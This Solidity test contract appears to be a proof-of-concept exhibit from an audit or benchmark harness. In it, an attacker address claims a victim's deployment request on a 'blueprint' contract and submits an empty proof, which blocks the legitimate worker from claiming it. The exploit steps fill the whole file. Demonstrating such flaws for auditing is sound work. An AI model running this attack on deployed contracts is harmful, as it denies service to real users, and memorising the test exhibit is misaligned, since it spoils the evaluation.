// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77AC);

    function _createReq(address user, bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createReq(VICTIM, pidA);
        bytes32 reqB = _createReq(VICTIM, pidB);

        // Probe before: legitimate worker claims request A
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA))
        );

        // Attack: attacker claims request B and submits an empty proof
        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);
        blueprint.submitProofOfDeployment(pidB, reqB, "");
        vm.stopPrank();

        // Probe after: legitimate worker tries to claim fresh request B
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB))
        );

        assertTrue(okBefore, "legit claim should succeed before attack");
        assertFalse(okAfter, "legit claim should be blocked after attack");
    }
}
